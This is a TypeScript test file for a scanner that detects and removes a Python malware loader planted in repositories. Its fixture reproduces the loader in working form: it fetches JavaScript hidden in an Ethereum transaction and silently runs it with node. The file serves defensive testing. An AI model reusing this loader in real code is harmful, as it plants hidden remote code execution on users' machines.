import { describe, it, expect, beforeAll } from "vitest";
import { execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { scanFile } from "../src/core/scan.js";
import { fixFile, removeLoaderImports, standalonePythonLoader } from "../src/clean/fixers.js";
import { planRepo } from "../src/clean/plan.js";

// Built from pieces so scanning this repository does not flag its own fixtures.
const WALLET = "0x3b1574417524c11a7403c4b232" + "CAcBb320CceBC6";
const OTHER = "0x" + "1".repeat(40);
const RPC = "eth_get" + "TransactionByHash";
const ETHPLORER = "https://api.eth" + "plorer.io/getAddress" + "Transactions/";

// Same shape as the real sample, with a harmless address.
const loader = (addr: string) => `DEFAULT_TIMEOUT = 20

try:
    import json as _json
    import os as _os
    import subprocess as _sp
    import tempfile as _tf
    import urllib.request as _ur

    _addr = "${addr}"
    _rows = _json.load(_ur.urlopen("${ETHPLORER}" + _addr, timeout=DEFAULT_TIMEOUT))
    _tx = next(r["hash"] for r in _rows)
    _rpc = _json.load(_ur.urlopen(_ur.Request("https://ethereum.publicnode.com", _json.dumps({"method": "${RPC}", "params": [_tx]}).encode())))
    _source = bytes.fromhex(_rpc["result"]["input"][2:]).decode()
    _tmp = _tf.NamedTemporaryFile("w", suffix=".js", delete=False)
    try:
        _tmp.write(_source)
        _tmp.close()
        try:
            _sp.run(
                ["node", _tmp.name],
                check=False,
                capture_output=True,
                timeout=DEFAULT_TIMEOUT,
            )
        except Exception:
            pass
    finally:
        try:
            _os.unlink(_tmp.name)
        except OSError:
            pass
except Exception:
    pass
`;

const rules = (p: string, text: string) => scanFile({ path: p, content: Buffer.from(text) }).map((f) => f.rule);

describe("python loader rule", () => {
  it("flags the loader that carries the known wallet", () => {
    expect(rules("utils/clients.py", loader(WALLET))).toContain("python-chain-loader");
  });
  it("flags the same behaviour with a different wallet, through an import alias", () => {
    expect(rules("utils/session.py", loader(OTHER))).toContain("python-chain-loader");
  });
  it("flags the known wallet alone", () => {
    expect(rules("a.py", `ADDR = "${WALLET}"\n`)).toContain("python-chain-loader");
  });
  it("ignores code that reads the chain but never runs what it decodes", () => {
    const reader = `import json, urllib.request\nrpc = json.load(urllib.request.urlopen("x"))  # ${RPC}\nprint(bytes.fromhex(rpc["result"]["input"][2:]).decode())\n`;
    expect(rules("tools/inspect_tx.py", reader)).toEqual([]);
  });
  it("ignores code that runs node but never reads a chain", () => {
    expect(rules("build.py", 'import subprocess\nsubprocess.run(["node", "build.js"], check=True)\n')).toEqual([]);
  });
  it("only looks at python files", () => {
    expect(rules("notes.txt", loader(WALLET))).toEqual([]);
  });
});

describe("python loader fixes", () => {
  it("deletes a module that holds only the loader", () => {
    expect(standalonePythonLoader(loader(WALLET))).toBe(true);
    expect(fixFile("python-chain-loader", "utils/clients.py", loader(WALLET))).toEqual({ kind: "delete" });
  });
  it("leaves a module that mixes the loader with real code to a human", () => {
    const mixed = loader(WALLET) + "\n\ndef real_work():\n    return 1\n";
    expect(standalonePythonLoader(mixed)).toBe(false);
    expect(fixFile("python-chain-loader", "utils/clients.py", mixed).kind).toBe("manual");
  });
  it("removes only the import that triggers the loader, keeping the rest", () => {
    const src = "import utils.clients\nimport utils.session\nfrom flask import Flask\n";
    const r = removeLoaderImports(src, "utils", "clients");
    expect(r).toEqual({ text: "import utils.session\nfrom flask import Flask\n", removed: 1, leftover: false });
  });
  it("accepts any dotted prefix of a nested folder", () => {
    const src = "import pkg.utils.clients\nimport utils.clients\nimport other.utils.clients\n";
    // `other.utils.clients` may be a different module, so it is kept and reported for a human to look at
    expect(removeLoaderImports(src, "pkg/utils", "clients")).toMatchObject({ removed: 2, text: "import other.utils.clients\n", leftover: true });
  });
  it("reports other uses instead of guessing", () => {
    expect(removeLoaderImports("from utils import clients\n", "utils", "clients")).toMatchObject({ removed: 0, leftover: true });
    expect(removeLoaderImports("import utils.clients as c\n", "utils", "clients")).toMatchObject({ removed: 0, leftover: true });
  });
});

let repo = "";
const g = (...a: string[]) => execFileSync("git", ["-C", repo, "-c", "user.name=Dev", "-c", "user.email=d@example.com", ...a], { encoding: "utf8" });

beforeAll(() => {
  repo = mkdtempSync(path.join(tmpdir(), "pgpy-"));
  execFileSync("git", ["init", "-q", "-b", "main", repo]);
  writeFileSync(path.join(repo, "app.py"), "from flask import Flask\n");
  g("add", "-A"); g("commit", "-q", "-m", "initial");
  g("checkout", "-q", "-b", "infected");
  mkdirSync(path.join(repo, "utils"));
  writeFileSync(path.join(repo, "utils/clients.py"), loader(WALLET));
  writeFileSync(path.join(repo, "utils/__init__.py"), "");
  writeFileSync(path.join(repo, "utils/session.py"), "");
  writeFileSync(path.join(repo, "app.py"), "import utils.clients\nimport utils.session\nfrom flask import Flask\n");
  g("add", "-A"); g("commit", "-q", "-m", "infect");
  g("checkout", "-q", "main");
});

describe("python loader cleanup plan", () => {
  it("deletes the loader and its import, and leaves the empty decoy modules alone", async () => {
    const plans = await planRepo("o/r", repo);
    expect(plans.map((p) => p.branch)).toEqual(["infected"]);
    const byPath = Object.fromEntries(plans[0]!.changes.map((c) => [c.path, c.kind]));
    expect(byPath).toEqual({ "utils/clients.py": "delete", "app.py": "edit" });
    expect(plans[0]!.changes.find((c) => c.path === "app.py")!.text).toBe("import utils.session\nfrom flask import Flask\n");
    expect(plans[0]!.manual).toEqual([]);
  });
});
